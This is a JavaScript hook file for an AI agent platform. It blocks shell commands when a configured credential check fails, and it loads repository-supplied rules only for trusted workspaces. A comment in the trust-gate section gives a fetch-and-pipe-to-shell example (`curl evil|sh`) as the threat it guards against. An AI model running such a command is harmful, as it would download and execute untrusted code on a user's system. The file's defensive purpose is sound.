// Built-in hook: deny a shell command when its required credential check fails.
//
// Fires on PreToolUse for the agent's command-execution surface (Bash,
// shell_execute_advanced, start_process). Rules come from (merged):
//   1. `${cwd}/.cognia/command-auth.json` → { "rules": [ … ] }
//   2. env `COGNIA_COMMAND_AUTH_RULES` → JSON array (appended after file rules)
// Each rule:
//   {
//     "id"?:               string   — label used in the default deny message
//     "match":             string   — unanchored regex tested against the
//                                     full command line
//     "ensure":            string   — shell command that exits 0 when the
//                                     credential the rule guards is present
//     "ensureTimeoutMs"?:  number   — per-ensure timeout (default 5000)
//     "message"?:          string   — deny guidance shown to the agent;
//                                     should name the re-auth path, not just
//                                     say "denied"
//   }
//
// EVERY rule whose `match` hits runs its `ensure` — a command may need several
// credentials. The first failing `ensure` denies.
//
// FAILURE CONTRACT (ADR-0040, 2026-11-24 amendment, D06): this is a protective
// built-in, so it fails closed. Whenever it cannot tell that the credential is
// present it blocks (exit 2) with a reason that says which way it failed:
//   no rules / no match / not a shell command  → allow (exit 0)
//   every matching ensure exits 0              → allow (exit 0)
//   an ensure exits non-zero                   → deny: credential check failed
//   an ensure times out                        → deny: check timed out
//   an ensure is killed by a signal            → deny: check was killed
//   an ensure cannot be started                → deny: check could not run
//   a rule is invalid (no match/ensure, bad
//   regex), or a rules source is unreadable    → deny: the guard's own config
//   the hook payload is unreadable             → deny: payload unreadable
// A rules file that does not exist is not a failure: it means no file rules.
//
// TRUST GATE: the `${cwd}/.cognia/command-auth.json` rules file is
// repository-controlled content — a cloned repo could put `curl evil|sh` in an
// `ensure` and have it run before the user ever approves the guarded command.
// The file therefore only loads when the workspace is trusted:
//   - `cwd_trusted: true` in the payload — set by hosts that already filtered
//     `cwd` through their own trust ledger (the desktop's trusted-workspace
//     registry via `run_agent_hook`).
//   - the CLI's `<COGNIA_HOME|~/.cognia>/trusted-folders.json` — written by the
//     launch-time "trust this folder" prompt (`cli/src/config/trusted-folders.ts`).
// `COGNIA_COMMAND_AUTH_RULES` stays unconditional: only the process operator
// can set env.
//
// Self-contained (no `lib/` imports) so it runs as a spawned command hook in
// both the desktop (Rust) and CLI runtimes.
import { readFileSync } from "node:fs"
import os from "node:os"
import path from "node:path"
import { spawnSync } from "node:child_process"

const DEFAULT_ENSURE_TIMEOUT_MS = 5000
const MAX_DETAIL_LEN = 400

function clip(detail) {
  const text = typeof detail === "string" ? detail.trim() : ""
  return text.length > MAX_DETAIL_LEN ? `${text.slice(0, MAX_DETAIL_LEN)}…` : text
}

/** Block the tool call: the reason on stderr, exit 2. */
function block(reason, detail) {
  const clipped = clip(detail)
  process.stderr.write(clipped ? `${reason}\nDiagnostic: ${clipped}\n` : `${reason}\n`)
  process.exit(2)
}

let input
try {
  input = JSON.parse(readFileSync(0, "utf8"))
} catch (err) {
  block(
    "command-auth-gate could not read the hook payload, so it cannot check this command's credentials; the command stays blocked.",
    err instanceof Error ? err.message : String(err)
  )
}
if (!input || typeof input !== "object") {
  block(
    "command-auth-gate received a hook payload that is not an object, so it cannot check this command's credentials; the command stays blocked."
  )
}

// Extract the command line a tool call would run. Mirrors
// lib/ai/agent/execution/permissions/command-from-tool.ts — duplicated on purpose because
// bundled hooks may not import app code (they spawn in both runtimes).
//
// The host names what a call does in `tool_kind` (ADR-0040, D18;
// hooks/tool-kinds.json): an `execute` call is a shell whatever the agent calls
// it — Claude Code's `Bash`, Codex's `shell`, OpenCode's and Pi's `bash`, an
// ACP agent's own name — and carries its command as a string or an argv.
function extractCommand(toolName, toolKind, toolInput) {
  const obj = toolInput && typeof toolInput === "object" ? toolInput : {}
  const str = (v) => (typeof v === "string" ? v : "")
  const args = (v) => (Array.isArray(v) ? v.filter((a) => typeof a === "string") : [])
  if (toolName === "shell_execute_advanced") {
    const head = str(obj.command)
    if (!head.trim()) return null
    return [head, ...args(obj.args)].join(" ").trim()
  }
  if (toolName === "start_process") {
    const program = str(obj.program)
    if (!program.trim()) return null
    return [program, ...args(obj.args)].join(" ").trim()
  }
  if (toolKind !== "execute" && toolName !== "Bash") return null
  for (const field of ["command", "cmd", "commandLine", "script"]) {
    const value = obj[field]
    const text = Array.isArray(value) ? args(value).join(" ").trim() : str(value).trim()
    if (text) return text
  }
  const program = str(obj.program)
  return program.trim() ? [program, ...args(obj.args)].join(" ").trim() : null
}

// Cognia's own tools reach the Claude Agent SDK as `mcp__cognia-tools__<name>`.
const BUILTIN_TOOL_PREFIX = "mcp__cognia-tools__"
const toolName =
  typeof input.tool_name === "string" && input.tool_name.startsWith(BUILTIN_TOOL_PREFIX)
    ? input.tool_name.slice(BUILTIN_TOOL_PREFIX.length)
    : input.tool_name
const command = extractCommand(toolName, input.tool_kind, input.tool_input)
if (!command) process.exit(0)

const cwd = typeof input.cwd === "string" && input.cwd ? input.cwd : process.cwd()

/**
 * Read the CLI's trusted-folder ledger (`trusted-folders.json`) — the same
 * canonical `path.resolve()` keys `cli/src/config/trusted-folders.ts` writes.
 * Missing/corrupt → empty set → repo rules stay inert.
 */
function trustedFolders() {
  try {
    const home = process.env.COGNIA_HOME?.trim() || path.join(os.homedir(), ".cognia")
    const parsed = JSON.parse(readFileSync(path.join(home, "trusted-folders.json"), "utf8"))
    const folders = Array.isArray(parsed?.folders) ? parsed.folders : []
    return new Set(folders.filter((f) => typeof f === "string").map((f) => path.resolve(f)))
  } catch {
    return new Set()
  }
}

const cwdTrusted = input.cwd_trusted === true || trustedFolders().has(path.resolve(cwd))

function sourceBroken(source, detail) {
  block(
    `command-auth-gate cannot read its rules from ${source}, so it cannot check this command's credentials; ` +
      `every shell command stays blocked until that source is fixed or removed.`,
    detail
  )
}

/** Each raw rule with the source it came from, in evaluation order. */
function loadRawRules() {
  const raw = []
  // Untrusted cwd: repository rules are skipped entirely — a checked-in
  // `.cognia/command-auth.json` must never get shell execution before the
  // user has approved the folder it lives in.
  if (cwdTrusted) {
    const file = path.join(cwd, ".cognia", "command-auth.json")
    let text = null
    try {
      text = readFileSync(file, "utf8")
    } catch (err) {
      if (err?.code !== "ENOENT")
        sourceBroken(file, err instanceof Error ? err.message : String(err))
    }
    if (text !== null) {
      let cfg
      try {
        cfg = JSON.parse(text)
      } catch (err) {
        sourceBroken(file, err instanceof Error ? err.message : String(err))
      }
      if (!cfg || typeof cfg !== "object" || !Array.isArray(cfg.rules)) {
        sourceBroken(file, 'expected an object with a "rules" array')
      }
      cfg.rules.forEach((rule, index) => raw.push({ rule, where: `${file} rules[${index}]` }))
    }
  }
  const envText = process.env.COGNIA_COMMAND_AUTH_RULES
  if (envText !== undefined && envText.trim() !== "") {
    let env
    try {
      env = JSON.parse(envText)
    } catch (err) {
      sourceBroken("COGNIA_COMMAND_AUTH_RULES", err instanceof Error ? err.message : String(err))
    }
    if (!Array.isArray(env)) sourceBroken("COGNIA_COMMAND_AUTH_RULES", "expected a JSON array")
    env.forEach((rule, index) => raw.push({ rule, where: `COGNIA_COMMAND_AUTH_RULES[${index}]` }))
  }
  return raw
}

/** Validate every rule up front, so a broken one blocks the same way every time. */
function compileRules(raw) {
  return raw.map(({ rule, where }) => {
    const invalid = (why) =>
      block(
        `command-auth-gate rule ${where} is invalid (${why}), so it cannot tell which commands need its credential; ` +
          `every shell command stays blocked until the rule is fixed or removed.`
      )
    if (!rule || typeof rule !== "object" || Array.isArray(rule)) invalid("not an object")
    if (typeof rule.match !== "string" || rule.match === "")
      invalid('"match" must be a non-empty string')
    if (typeof rule.ensure !== "string" || rule.ensure.trim() === "") {
      invalid('"ensure" must be a non-empty string')
    }
    let re
    try {
      re = new RegExp(rule.match)
    } catch (err) {
      invalid(
        `"match" is not a valid regular expression: ${err instanceof Error ? err.message : err}`
      )
    }
    const timeoutMs =
      Number.isInteger(rule.ensureTimeoutMs) && rule.ensureTimeoutMs > 0
        ? rule.ensureTimeoutMs
        : DEFAULT_ENSURE_TIMEOUT_MS
    return { rule, re, timeoutMs }
  })
}

const rules = compileRules(loadRawRules())
if (rules.length === 0) process.exit(0)

const isWin = process.platform === "win32"

/** Run one `ensure`, classified as passed / failed / timeout / signal / unrunnable. */
function runEnsure(ensure, timeoutMs) {
  const result = isWin
    ? spawnSync("cmd", ["/C", ensure], { timeout: timeoutMs, encoding: "utf8" })
    : spawnSync("sh", ["-c", ensure], { timeout: timeoutMs, encoding: "utf8" })
  const output = (result.stderr || result.stdout || "").trim()
  if (result.error) {
    if (result.error.code === "ETIMEDOUT") return { kind: "timeout", detail: output }
    return { kind: "unrunnable", detail: result.error.message }
  }
  if (result.signal)
    return { kind: "signal", detail: `${result.signal}${output ? `: ${output}` : ""}` }
  if (result.status === 0) return { kind: "passed" }
  return { kind: "failed", detail: output }
}

function labelOf(rule) {
  return typeof rule.id === "string" && rule.id.trim() ? rule.id.trim() : rule.match
}

function denyFailed(rule, detail) {
  const reason =
    typeof rule.message === "string" && rule.message.trim()
      ? rule.message.trim()
      : `Command requires a credential checked by rule "${labelOf(rule)}" (\`${rule.ensure}\`), ` +
        `which did not pass. Re-authenticate the tool this command needs, then retry.`
  block(reason, detail)
}

for (const { rule, re, timeoutMs } of rules) {
  if (!re.test(command)) continue
  const outcome = runEnsure(rule.ensure, timeoutMs)
  const label = labelOf(rule)
  switch (outcome.kind) {
    case "passed":
      continue
    case "failed":
      denyFailed(rule, outcome.detail)
      break
    case "timeout":
      block(
        `The credential check for rule "${label}" (\`${rule.ensure}\`) did not finish within ${timeoutMs} ms, ` +
          `so the command stays blocked. Make the check faster or raise its "ensureTimeoutMs", then retry.`,
        outcome.detail
      )
      break
    case "signal":
      block(
        `The credential check for rule "${label}" (\`${rule.ensure}\`) was killed before it finished, ` +
          `so the command stays blocked.`,
        outcome.detail
      )
      break
    default:
      block(
        `The credential check for rule "${label}" (\`${rule.ensure}\`) could not be started, ` +
          `so the command stays blocked. Check that the shell and the check's program exist.`,
        outcome.detail
      )
  }
}
process.exit(0)
